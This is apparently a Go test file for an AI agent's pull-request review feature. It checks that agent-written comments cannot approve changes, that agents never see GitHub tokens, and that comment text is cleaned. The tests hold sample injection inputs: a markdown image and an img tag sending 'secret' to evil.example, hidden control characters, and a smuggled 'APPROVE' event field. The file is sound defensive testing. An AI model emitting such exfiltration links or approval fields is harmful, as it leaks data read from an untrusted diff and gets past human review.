// SPDX-License-Identifier: Apache-2.0

package review

import (
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"regexp"
	"strings"
	"testing"
	"unicode"
	"unicode/utf8"

	"github.com/rysh-ai/rysh-cli-code/internal/agentenv"
)

// Design 139 (PR-REVIEW a): the daemon's half of a PR review, against the
// fake GitHub on loopback (fakeToken; the real names are unset).

func TestCreateReviewPostsLineComments(t *testing.T) {
	f := newFakeMergeGitHub(t)
	f.set("POST "+repoPath+"/pulls/7/reviews", 200, `{"id":99}`)
	g := newTestGitHub(t)
	id, err := g.CreateReview(context.Background(), 7, headSHA, "two findings",
		[]ReviewComment{{Path: "a.go", Line: 3, Side: "RIGHT", Body: "nil map write"}, {Path: "b.go", Line: 1, Side: "LEFT", Body: "lost check"}})
	if err != nil || id != 99 {
		t.Fatalf("CreateReview = %d, %v", id, err)
	}
	if n := f.called("POST " + repoPath + "/pulls/7/reviews"); n != 1 || len(f.calls) != 1 {
		t.Fatalf("calls = %v, want one POST", f.calls)
	}
	if f.auth[0] != "Bearer "+fakeToken {
		t.Fatalf("Authorization = %q", f.auth[0])
	}
	if strings.Contains(f.bodies[0], fakeToken) {
		t.Fatal("the token is in the request body")
	}
	var body map[string]json.RawMessage
	if err := json.Unmarshal([]byte(f.bodies[0]), &body); err != nil {
		t.Fatal(err)
	}
	var keys []string
	for k := range body {
		keys = append(keys, k)
	}
	if len(body) != 4 || string(body["commit_id"]) != `"`+headSHA+`"` || string(body["event"]) != `"COMMENT"` || string(body["body"]) != `"two findings"` {
		t.Fatalf("POST body = %s (keys %v)", f.bodies[0], keys)
	}
	var cs []map[string]any
	_ = json.Unmarshal(body["comments"], &cs)
	if len(cs) != 2 || cs[0]["path"] != "a.go" || cs[0]["line"] != float64(3) || cs[0]["side"] != "RIGHT" || cs[0]["body"] != "nil map write" ||
		cs[1]["side"] != "LEFT" || len(cs[0]) != 4 {
		t.Fatalf("comments = %s", body["comments"])
	}
}

// The event is never chosen by the caller: an agent's review never approves
// or requests changes. Bad input never reaches GitHub; a refusal is one call.
func TestCreateReviewIsCommentOnlyAndRefusesBadInput(t *testing.T) {
	f := newFakeMergeGitHub(t)
	f.set("POST "+repoPath+"/pulls/7/reviews", 200, `{"id":1}`)
	g := newTestGitHub(t)
	ok := []ReviewComment{{Path: "a.go", Line: 3, Side: "RIGHT", Body: "x"}}
	for name, c := range map[string]struct {
		n         int
		sha, body string
		cs        []ReviewComment
	}{
		"short sha":      {7, "short", "s", ok},
		"zero pr":        {0, headSHA, "s", ok},
		"nothing to say": {7, headSHA, "", nil},
		"line 0":         {7, headSHA, "s", []ReviewComment{{Path: "a.go", Line: 0, Side: "RIGHT", Body: "x"}}},
		"side":           {7, headSHA, "s", []ReviewComment{{Path: "a.go", Line: 3, Side: "MIDDLE", Body: "x"}}},
		"no path":        {7, headSHA, "s", []ReviewComment{{Path: "", Line: 3, Side: "RIGHT", Body: "x"}}},
		"over the cap":   {7, headSHA, "s", make([]ReviewComment, MaxReviewComments+1)},
	} {
		if _, err := g.CreateReview(context.Background(), c.n, c.sha, c.body, c.cs); err == nil {
			t.Errorf("%s: accepted", name)
		}
	}
	if len(f.calls) != 0 {
		t.Fatalf("a refused review reached GitHub: %v", f.calls)
	}
	if _, err := g.CreateReview(context.Background(), 7, headSHA, "s", ok); err != nil {
		t.Fatalf("guard: a good review is refused: %v", err)
	}
	if !strings.Contains(f.bodies[0], `"event":"COMMENT"`) {
		t.Fatalf("event: %s", f.bodies[0])
	}
	f.set("POST "+repoPath+"/pulls/7/reviews", 422, `{"message":"Line could not be resolved"}`)
	if _, err := g.CreateReview(context.Background(), 7, headSHA, "s", ok); !errors.Is(err, ErrGitHub) || !strings.Contains(err.Error(), "422") {
		t.Fatalf("422 -> %v", err)
	}
	if n := f.called("POST " + repoPath + "/pulls/7/reviews"); n != 2 {
		t.Fatalf("POST calls = %d, want 2 (no retry)", n)
	}
}

func TestPRFilesReadsEveryPage(t *testing.T) {
	f := newFakeMergeGitHub(t)
	page := func(from, n int) string {
		var fs []map[string]string
		for i := from; i < from+n; i++ {
			fs = append(fs, map[string]string{"filename": fmt.Sprintf("f%03d.go", i), "status": "modified", "patch": "@@ -1 +1 @@\n-a\n+b"})
		}
		b, _ := json.Marshal(fs)
		return string(b)
	}
	f.set("GET "+repoPath+"/pulls/7/files?page=1", 200, page(0, 100))
	f.set("GET "+repoPath+"/pulls/7/files?page=2", 200, page(100, 1))
	files, err := newTestGitHub(t).PRFiles(context.Background(), 7)
	if err != nil || len(files) != 101 || files[100].Path != "f100.go" || files[0].Patch == "" || files[0].Status != "modified" {
		t.Fatalf("PRFiles = %d files, %v", len(files), err)
	}
	f.set("GET "+repoPath+"/pulls/8/files", 500, `{"message":"boom"}`)
	if _, err := newTestGitHub(t).PRFiles(context.Background(), 8); !errors.Is(err, ErrGitHub) {
		t.Fatalf("500 -> %v", err)
	}
}

// a.go: old lines 1-3 (2 removed), new lines 1-4 (2 and 3 added).
var planFiles = []PRFile{
	{Path: "a.go", Status: "modified", Patch: "@@ -1,3 +1,4 @@\n ctx1\n-old2\n+new2\n+new3\n ctx3"},
	{Path: "img.png", Status: "added", Patch: ""},
}

func TestFindingsOutsideTheDiffAreDropped(t *testing.T) {
	p := PlanReview(Findings{Summary: "s", Comments: []ReviewComment{
		{Path: "a.go", Line: 2, Side: "RIGHT", Body: "keep new 2"},
		{Path: "a.go", Line: 2, Side: "LEFT", Body: "keep old 2"},
		{Path: "a.go", Line: 4, Side: "", Body: "keep new 4, side defaults to RIGHT"},
		{Path: "a.go", Line: 4, Side: "LEFT", Body: "drop: old side ends at 3"},
		{Path: "a.go", Line: 9, Side: "RIGHT", Body: "drop: past the hunk"},
		{Path: "b.go", Line: 1, Side: "RIGHT", Body: "drop: not in the PR"},
		{Path: "./a.go", Line: 2, Side: "RIGHT", Body: "drop: not the diff's spelling"},
		{Path: "a.go", Line: 2, Side: "right", Body: "drop: side is exact"},
		{Path: "img.png", Line: 1, Side: "RIGHT", Body: "drop: no patch"},
	}}, planFiles)
	want := []ReviewComment{{"a.go", 2, "RIGHT", "keep new 2"}, {"a.go", 2, "LEFT", "keep old 2"}, {"a.go", 4, "RIGHT", "keep new 4, side defaults to RIGHT"}}
	if fmt.Sprint(p.Comments) != fmt.Sprint(want) || p.Dropped != 6 {
		t.Fatalf("plan = %+v dropped %d, want %+v dropped 6", p.Comments, p.Dropped, want)
	}
	if !strings.Contains(p.Body, "6 finding(s) not on a line of this diff were left out") {
		t.Errorf("body does not count the dropped findings:\n%s", p.Body)
	}
}

// The comments are shown on GitHub to everyone who can read the PR and are
// written by an agent that read an untrusted diff: no hidden or reordering
// characters, no mention that pings a person, and nothing GitHub fetches by
// itself (markdown images, HTML tags), which would carry what the agent read
// to a server of the diff author's choosing; no suggestion block a person
// could commit with one click (r3 LOW).
func TestFindingBodiesArePlainText(t *testing.T) {
	hidden := []rune{0x07, 0x1b, 0x0d, 0x7f, 0x9b, 0x202e, 0x2066, 0x200b, 0xfeff}
	var dirty strings.Builder
	dirty.WriteString("line one")
	for _, r := range hidden {
		dirty.WriteRune(r)
	}
	dirty.WriteString("\nask @octocat and @acme/core, mail a@b.example; ![x](https://evil.example/p?d=secret) <img src=https://evil.example/i> done")
	dirty.WriteString("\n```suggestion\nreturn nil\n```\n~~~ suggestion\nx\n~~~")
	p := PlanReview(Findings{Summary: dirty.String(), Comments: []ReviewComment{{Path: "a.go", Line: 2, Side: "RIGHT", Body: dirty.String()}}}, planFiles)
	if len(p.Comments) != 1 {
		t.Fatalf("comment dropped: %+v", p)
	}
	for what, s := range map[string]string{"comment": p.Comments[0].Body, "review body": p.Body} {
		for _, r := range s {
			if r != '\n' && (unicode.IsControl(r) || unicode.Is(unicode.Cf, r)) {
				t.Errorf("%s keeps %U", what, r)
			}
		}
		for _, bad := range []string{"![", "<", " @octocat", " @acme/core"} {
			if strings.Contains(s, bad) {
				t.Errorf("%s keeps %q:\n%s", what, bad, s)
			}
		}
		if regexp.MustCompile("(?m)^[ \t]*(```|~~~)[ \t]*suggestion").MatchString(s) {
			t.Errorf("%s keeps a one-click suggestion block:\n%s", what, s)
		}
		for _, good := range []string{"line one\nask", "`@octocat`", "`@acme/core`", "a@b.example", "done", "return nil"} {
			if !strings.Contains(s, good) {
				t.Errorf("%s lost %q:\n%s", what, good, s)
			}
		}
	}
	if !strings.Contains(p.Body, "written by an AI agent") {
		t.Errorf("review body does not say an AI agent wrote it:\n%s", p.Body)
	}
}

func TestFindingsCapped(t *testing.T) {
	var cs []ReviewComment
	for i := 0; i < MaxReviewComments+10; i++ {
		cs = append(cs, ReviewComment{Path: "a.go", Line: 1, Side: "RIGHT", Body: fmt.Sprint("finding ", i)})
	}
	cs[0].Body = strings.Repeat("é", MaxReviewCommentBody+500)
	cs[1].Body = string([]rune{0x1b, 0x200b})
	p := PlanReview(Findings{Summary: strings.Repeat("s", MaxReviewSummary+1000), Comments: cs}, planFiles)
	if len(p.Comments) != MaxReviewComments || p.Dropped != 10 {
		t.Fatalf("kept %d dropped %d, want %d and 10 (9 over the cap, 1 empty once cleaned)", len(p.Comments), p.Dropped, MaxReviewComments)
	}
	if n := utf8.RuneCountInString(p.Comments[0].Body); n > MaxReviewCommentBody || n < MaxReviewCommentBody-10 {
		t.Errorf("long comment = %d runes, want just under %d", n, MaxReviewCommentBody)
	}
	if n := utf8.RuneCountInString(p.Body); n > MaxReviewSummary+500 {
		t.Errorf("review body = %d runes, summary cap %d", n, MaxReviewSummary)
	}
}

func TestParseFindingsIsStrict(t *testing.T) {
	good := `{"summary":"s","comments":[{"path":"a.go","line":2,"side":"RIGHT","body":"x"}]}`
	f, err := ParseFindings([]byte(good))
	if err != nil || f.Summary != "s" || len(f.Comments) != 1 || f.Comments[0].Line != 2 {
		t.Fatalf("ParseFindings(good) = %+v, %v", f, err)
	}
	for name, raw := range map[string]string{
		"unknown top field":     `{"summary":"s","event":"APPROVE"}`,
		"unknown comment field": `{"comments":[{"path":"a.go","line":2,"commit_id":"x","body":"x"}]}`,
		"trailing data":         good + `{"summary":"t"}`,
		"not json":              `summary: s`,
		"too big":               `{"summary":"` + strings.Repeat("s", MaxFindingsBytes) + `"}`,
	} {
		if _, err := ParseFindings([]byte(raw)); err == nil {
			t.Errorf("%s: accepted", name)
		}
	}
}

// Guard (passes before design 139): the reviewer pane is an agent pane, and
// agentenv drops every name the daemon reads its token from.
func TestReviewTokenNamesAreDeniedToAgents(t *testing.T) {
	for _, n := range TokenNames {
		if !agentenv.Denied(n) {
			t.Errorf("%s reaches agent panes", n)
		}
	}
}

func TestExtractFindingsTakesTheLastMarkedBlock(t *testing.T) {
	block := func(summary string) string {
		return "notes\n" + FindingsBegin + "\n" + `{"summary":"` + summary + `","comments":[]}` + "\n" + FindingsEnd + "\ntrailing words"
	}
	f, err := ExtractFindings([]string{block("first"), "no block here", block("second") + "\n" + "more"})
	if err != nil || f.Summary != "second" {
		t.Fatalf("ExtractFindings = %+v, %v; want the last block", f, err)
	}
	for name, texts := range map[string][]string{
		"none":        {"just words"},
		"unclosed":    {FindingsBegin + "\n{}"},
		"bad json":    {FindingsBegin + "\n{summary}\n" + FindingsEnd},
		"strict":      {FindingsBegin + "\n" + `{"summary":"s","event":"APPROVE"}` + "\n" + FindingsEnd},
		"empty input": nil,
	} {
		if _, err := ExtractFindings(texts); err == nil {
			t.Errorf("%s: accepted", name)
		}
	}
}
